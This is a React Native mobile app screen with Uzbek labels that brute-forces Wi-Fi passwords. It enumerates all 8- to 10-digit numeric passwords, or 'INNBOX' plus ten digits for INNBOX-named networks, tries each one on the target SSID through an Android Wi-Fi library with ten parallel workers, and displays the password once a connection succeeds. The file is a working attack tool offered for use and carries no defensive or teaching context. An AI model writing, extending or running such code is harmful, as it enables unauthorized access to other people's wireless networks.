import { Feather } from "@expo/vector-icons";
import * as Haptics from "expo-haptics";
import { router, useLocalSearchParams } from "expo-router";
import React, { useCallback, useEffect, useRef, useState } from "react";
import {
  Alert,
  BackHandler,
  Platform,
  ScrollView,
  StyleSheet,
  Text,
  TouchableOpacity,
  View,
} from "react-native";
import { useSafeAreaInsets } from "react-native-safe-area-context";

import { useColors } from "@/hooks/useColors";
import {
  formatTime,
  stageName,
  totalPasswordCount,
} from "@/utils/passwordGenerator";

const WORKERS = 10;

const WORKER_COLORS = [
  "#22C55E", "#38BDF8", "#F59E0B", "#EF4444", "#A78BFA",
  "#EC4899", "#14B8A6", "#F97316", "#6366F1", "#84CC16",
];

interface WorkerState {
  id: number;
  current: string;
  tried: number;
  done: boolean;
}

function* passwordGenerator(ssid: string): Generator<{ password: string; stage: 1 | 2 | 3; digits: 8 | 9 | 10 }> {
  const isInnbox = ssid.toUpperCase().startsWith("INNBOX");

  if (isInnbox) {
    for (let n = 1_000_000_000; n <= 9_999_999_999; n++) {
      yield { password: `INNBOX${n}`, stage: 1, digits: 10 };
    }
  } else {
    for (let n = 1_000_000_000; n <= 9_999_999_999; n++) {
      yield { password: String(n), stage: 1, digits: 10 };
    }
    for (let n = 100_000_000; n <= 999_999_999; n++) {
      yield { password: String(n), stage: 2, digits: 9 };
    }
    for (let n = 10_000_000; n <= 99_999_999; n++) {
      yield { password: String(n), stage: 3, digits: 8 };
    }
  }
}

async function tryWifiPassword(
  WifiManager: any,
  ssid: string,
  password: string
): Promise<boolean> {
  try {
    await WifiManager.connectToProtectedSSID(ssid, password, false, false);
    await new Promise((r) => setTimeout(r, 3500));
    const current = await WifiManager.getCurrentWifiSSID();
    const clean =
      typeof current === "string" ? current.replace(/^"|"$/g, "") : "";
    return clean === ssid;
  } catch {
    return false;
  }
}

async function tryDemo(_ssid: string, _password: string): Promise<boolean> {
  await new Promise((r) => setTimeout(r, 5 + Math.random() * 8));
  return false;
}

export default function TestingScreen() {
  const colors = useColors();
  const insets = useSafeAreaInsets();
  const { ssid } = useLocalSearchParams<{ ssid: string }>();
  const topPad = Platform.OS === "web" ? Math.max(insets.top, 67) : insets.top;
  const bottomPad = Platform.OS === "web" ? 34 : insets.bottom;

  const [workers, setWorkers] = useState<WorkerState[]>(
    Array.from({ length: WORKERS }, (_, i) => ({
      id: i, current: "...", tried: 0, done: false,
    }))
  );
  const [totalTried, setTotalTried] = useState(0);
  const [currentStage, setCurrentStage] = useState<1 | 2 | 3>(1);
  const [currentDigits, setCurrentDigits] = useState<8 | 9 | 10>(10);
  const [elapsed, setElapsed] = useState(0);
  const [paused, setPaused] = useState(false);
  const [finished, setFinished] = useState(false);
  const [log, setLog] = useState<string[]>([]);

  const foundRef = useRef(false);
  const pauseRef = useRef(false);
  const cancelRef = useRef(false);
  const startTimeRef = useRef(Date.now());
  const triedRef = useRef<number[]>(new Array(WORKERS).fill(0));

  const addLog = (msg: string) =>
    setLog((p) => [msg, ...p].slice(0, 20));

  const handleStop = useCallback(() => {
    Alert.alert(
      "To'xtatish",
      "Qidiruvni to'xtatib bosh sahifaga qaytish?",
      [
        { text: "Davom etish", style: "cancel" },
        {
          text: "Ha, to'xtat",
          style: "destructive",
          onPress: () => {
            cancelRef.current = true;
            router.replace("/");
          },
        },
      ]
    );
  }, []);

  // Android hardware back button
  useEffect(() => {
    if (Platform.OS !== "android") return;
    const sub = BackHandler.addEventListener("hardwareBackPress", () => {
      handleStop();
      return true;
    });
    return () => sub.remove();
  }, [handleStop]);

  useEffect(() => {
    const timer = setInterval(
      () => setElapsed(Math.floor((Date.now() - startTimeRef.current) / 1000)),
      1000
    );

    let WifiMgr: any = null;

    const init = async () => {
      if (Platform.OS === "android") {
        try {
          WifiMgr = (await import("react-native-wifi-reborn")).default;
        } catch {
          WifiMgr = null;
        }
      }

      const tryFn = WifiMgr
        ? (s: string, p: string) => tryWifiPassword(WifiMgr, s, p)
        : tryDemo;

      const gen = passwordGenerator(ssid || "");
      const queue: { password: string; stage: 1|2|3; digits: 8|9|10 }[] = [];
      let queueDone = false;

      const BATCH = 2000;
      const fillQueue = () => {
        while (queue.length < BATCH && !queueDone) {
          const next = gen.next();
          if (next.done) { queueDone = true; break; }
          queue.push(next.value);
        }
      };
      fillQueue();

      const workerTasks = Array.from({ length: WORKERS }, (_, wId) =>
        (async () => {
          while (!cancelRef.current && !foundRef.current) {
            if (queue.length === 0) {
              if (queueDone) break;
              fillQueue();
              await new Promise((r) => setTimeout(r, 10));
              continue;
            }

            const entry = queue.shift()!;

            while (pauseRef.current) {
              await new Promise((r) => setTimeout(r, 200));
              if (cancelRef.current) return;
            }

            const ok = await tryFn(ssid, entry.password);
            triedRef.current[wId]++;

            if (ok && !foundRef.current) {
              foundRef.current = true;
              const totalDone = triedRef.current.reduce((a, b) => a + b, 0);
              if (Platform.OS !== "web") {
                Haptics.notificationAsync(Haptics.NotificationFeedbackType.Success);
              }
              clearInterval(timer);
              router.replace({
                pathname: "/success",
                params: {
                  password: entry.password,
                  ssid,
                  triedCount: String(totalDone),
                },
              });
              return;
            }

            const localTried = triedRef.current[wId];
            if (localTried % 50 === 0) {
              const totalDone = triedRef.current.reduce((a, b) => a + b, 0);
              setTotalTried(totalDone);
              setCurrentStage(entry.stage);
              setCurrentDigits(entry.digits);

              setWorkers((prev) =>
                prev.map((w) =>
                  w.id === wId
                    ? { ...w, current: entry.password, tried: localTried }
                    : w
                )
              );

              if (localTried % 2000 === 0) {
                addLog(`Oqim ${wId + 1}: ${entry.password}`);
              }
            }

            if (queue.length < 500) fillQueue();
          }

          setWorkers((prev) =>
            prev.map((w) => (w.id === wId ? { ...w, done: true } : w))
          );
        })()
      );

      Promise.all(workerTasks).then(() => {
        clearInterval(timer);
        if (!foundRef.current && !cancelRef.current) {
          setFinished(true);
          addLog("Barcha variantlar tekshirildi — topilmadi");
          if (Platform.OS !== "web") {
            Haptics.notificationAsync(Haptics.NotificationFeedbackType.Error);
          }
        }
      });
    };

    init();

    return () => {
      clearInterval(timer);
      cancelRef.current = true;
    };
  }, [ssid]);

  const handlePause = () => {
    pauseRef.current = !pauseRef.current;
    setPaused((v) => !v);
  };

  const total = totalPasswordCount(ssid || "");
  const progress = Math.min(totalTried / total, 1);
  const speed = elapsed > 0 ? Math.round(totalTried / elapsed) : 0;
  const eta = speed > 0 ? Math.round((total - totalTried) / speed) : 0;

  return (
    <View style={[styles.root, { backgroundColor: colors.background }]}>
      <ScrollView
        contentContainerStyle={[
          styles.content,
          { paddingTop: topPad + 12, paddingBottom: bottomPad + 110 },
        ]}
      >
        {/* Header */}
        <View style={styles.hRow}>
          <TouchableOpacity
            onPress={handleStop}
            style={[styles.backBtn, { backgroundColor: colors.card, borderColor: colors.border }]}
          >
            <Feather name="x" size={16} color={colors.mutedForeground} />
          </TouchableOpacity>
          <View style={{ flex: 1 }}>
            <Text style={[styles.hTitle, { color: colors.foreground }]}>
              Parallel Qidiruv
            </Text>
            <Text style={[styles.hSub, { color: colors.mutedForeground }]} numberOfLines={1}>
              {ssid} · {stageName(currentStage, currentDigits)}
            </Text>
          </View>
          <View style={[styles.speedBadge, { backgroundColor: colors.card }]}>
            <Text style={[styles.speedNum, { color: colors.primary }]}>{speed}</Text>
            <Text style={[styles.speedUnit, { color: colors.mutedForeground }]}>/s</Text>
          </View>
        </View>

        {/* Progress bar */}
        <View style={[styles.progWrap, { backgroundColor: colors.card }]}>
          <View
            style={[
              styles.progBar,
              {
                backgroundColor: colors.primary,
                width: `${Math.max(progress * 100, 0.5)}%` as any,
              },
            ]}
          />
        </View>

        {/* Stats */}
        <View style={styles.statsRow}>
          <View style={styles.statItem}>
            <Text style={[styles.statNum, { color: colors.foreground }]}>
              {(totalTried / 1_000_000).toFixed(2)}M
            </Text>
            <Text style={[styles.statLabel, { color: colors.mutedForeground }]}>Sinab ko'rildi</Text>
          </View>
          <View style={styles.statItem}>
            <Text style={[styles.statNum, { color: colors.foreground }]}>
              {formatTime(elapsed)}
            </Text>
            <Text style={[styles.statLabel, { color: colors.mutedForeground }]}>O'tgan vaqt</Text>
          </View>
          <View style={styles.statItem}>
            <Text style={[styles.statNum, { color: colors.foreground }]}>
              {eta > 0 ? formatTime(eta) : "—"}
            </Text>
            <Text style={[styles.statLabel, { color: colors.mutedForeground }]}>Qolgan vaqt</Text>
          </View>
        </View>

        {/* Workers grid */}
        <Text style={[styles.sectionLabel, { color: colors.mutedForeground }]}>
          {WORKERS} ta parallel oqim
        </Text>
        <View style={styles.workersGrid}>
          {workers.map((w, i) => (
            <View
              key={w.id}
              style={[
                styles.workerCard,
                {
                  backgroundColor: colors.card,
                  borderColor: w.done ? colors.border : WORKER_COLORS[i] + "40",
                  borderLeftColor: WORKER_COLORS[i],
                },
              ]}
            >
              <Text style={[styles.workerLabel, { color: WORKER_COLORS[i] }]}>
                Oqim {w.id + 1}
              </Text>
              <Text
                style={[styles.workerCurrent, { color: w.done ? colors.mutedForeground : colors.foreground }]}
                numberOfLines={1}
              >
                {w.done ? "Tugadi" : w.current}
              </Text>
              <Text style={[styles.workerTried, { color: colors.mutedForeground }]}>
                {w.tried.toLocaleString()} ta
              </Text>
            </View>
          ))}
        </View>

        {/* Log */}
        {log.length > 0 && (
          <>
            <Text style={[styles.sectionLabel, { color: colors.mutedForeground }]}>
              So'nggi faoliyat
            </Text>
            {log.slice(0, 6).map((line, i) => (
              <Text key={i} style={[styles.logLine, { color: colors.mutedForeground }]} numberOfLines={1}>
                {line}
              </Text>
            ))}
          </>
        )}

        {/* Finished notice */}
        {finished && (
          <View style={[styles.failBox, { backgroundColor: colors.destructive + "15", borderColor: colors.destructive + "40" }]}>
            <Feather name="alert-circle" size={20} color={colors.destructive} />
            <Text style={[styles.failText, { color: colors.destructive }]}>
              Barcha parollar tekshirildi. Parol topilmadi.
            </Text>
            <TouchableOpacity
              style={[styles.failBtn, { borderColor: colors.border }]}
              onPress={() => { cancelRef.current = true; router.replace("/"); }}
            >
              <Text style={[styles.failBtnText, { color: colors.mutedForeground }]}>Qaytish</Text>
            </TouchableOpacity>
          </View>
        )}
      </ScrollView>

      {/* Bottom controls */}
      <View
        style={[
          styles.controls,
          {
            backgroundColor: colors.background,
            borderTopColor: colors.border,
            paddingBottom: bottomPad + 8,
          },
        ]}
      >
        <TouchableOpacity
          style={[styles.pauseBtn, { backgroundColor: paused ? colors.primary : colors.card }]}
          onPress={handlePause}
        >
          <Feather
            name={paused ? "play" : "pause"}
            size={18}
            color={paused ? "#fff" : colors.foreground}
          />
          <Text style={[styles.pauseText, { color: paused ? "#fff" : colors.foreground }]}>
            {paused ? "Davom ettirish" : "Pauza"}
          </Text>
        </TouchableOpacity>
        <TouchableOpacity
          style={[styles.stopBtn, { borderColor: colors.border }]}
          onPress={handleStop}
        >
          <Feather name="square" size={16} color={colors.mutedForeground} />
          <Text style={[styles.stopText, { color: colors.mutedForeground }]}>To'xtat</Text>
        </TouchableOpacity>
      </View>
    </View>
  );
}

const styles = StyleSheet.create({
  root: { flex: 1 },
  content: { paddingHorizontal: 14, gap: 10 },

  hRow: { flexDirection: "row", alignItems: "center", gap: 12, marginBottom: 4 },
  backBtn: {
    width: 36, height: 36, borderRadius: 10, borderWidth: 1,
    alignItems: "center", justifyContent: "center",
  },
  hTitle: { fontFamily: "Inter_700Bold", fontSize: 17 },
  hSub: { fontFamily: "Inter_400Regular", fontSize: 12, marginTop: 1 },
  speedBadge: {
    flexDirection: "row", alignItems: "baseline", gap: 2,
    paddingHorizontal: 10, paddingVertical: 6, borderRadius: 10,
  },
  speedNum: { fontFamily: "Inter_700Bold", fontSize: 18 },
  speedUnit: { fontFamily: "Inter_400Regular", fontSize: 11 },

  progWrap: { height: 6, borderRadius: 3, overflow: "hidden" },
  progBar: { height: "100%", borderRadius: 3 },

  statsRow: { flexDirection: "row", gap: 8 },
  statItem: { flex: 1, alignItems: "center", gap: 2 },
  statNum: { fontFamily: "Inter_700Bold", fontSize: 16 },
  statLabel: { fontFamily: "Inter_400Regular", fontSize: 10 },

  sectionLabel: {
    fontFamily: "Inter_500Medium", fontSize: 11,
    textTransform: "uppercase", letterSpacing: 0.8,
  },
  workersGrid: { flexDirection: "row", flexWrap: "wrap", gap: 8 },
  workerCard: {
    width: "47%", padding: 10, borderRadius: 10,
    borderWidth: 1, borderLeftWidth: 3, gap: 3,
  },
  workerLabel: { fontFamily: "Inter_700Bold", fontSize: 11 },
  workerCurrent: { fontFamily: "Inter_500Medium", fontSize: 12 },
  workerTried: { fontFamily: "Inter_400Regular", fontSize: 10 },

  logLine: { fontFamily: "Inter_400Regular", fontSize: 11 },

  failBox: {
    borderRadius: 13, borderWidth: 1, padding: 16,
    gap: 10, alignItems: "center",
  },
  failText: { fontFamily: "Inter_500Medium", fontSize: 14, textAlign: "center" },
  failBtn: {
    paddingHorizontal: 20, paddingVertical: 8, borderRadius: 8, borderWidth: 1,
  },
  failBtnText: { fontFamily: "Inter_600SemiBold", fontSize: 13 },

  controls: {
    position: "absolute", bottom: 0, left: 0, right: 0,
    flexDirection: "row", gap: 10,
    paddingHorizontal: 14, paddingTop: 12, borderTopWidth: 1,
  },
  pauseBtn: {
    flex: 1, flexDirection: "row", alignItems: "center",
    justifyContent: "center", gap: 8, padding: 13, borderRadius: 12,
  },
  pauseText: { fontFamily: "Inter_700Bold", fontSize: 14 },
  stopBtn: {
    flexDirection: "row", alignItems: "center", gap: 6,
    padding: 13, borderRadius: 12, borderWidth: 1,
  },
  stopText: { fontFamily: "Inter_600SemiBold", fontSize: 13 },
});
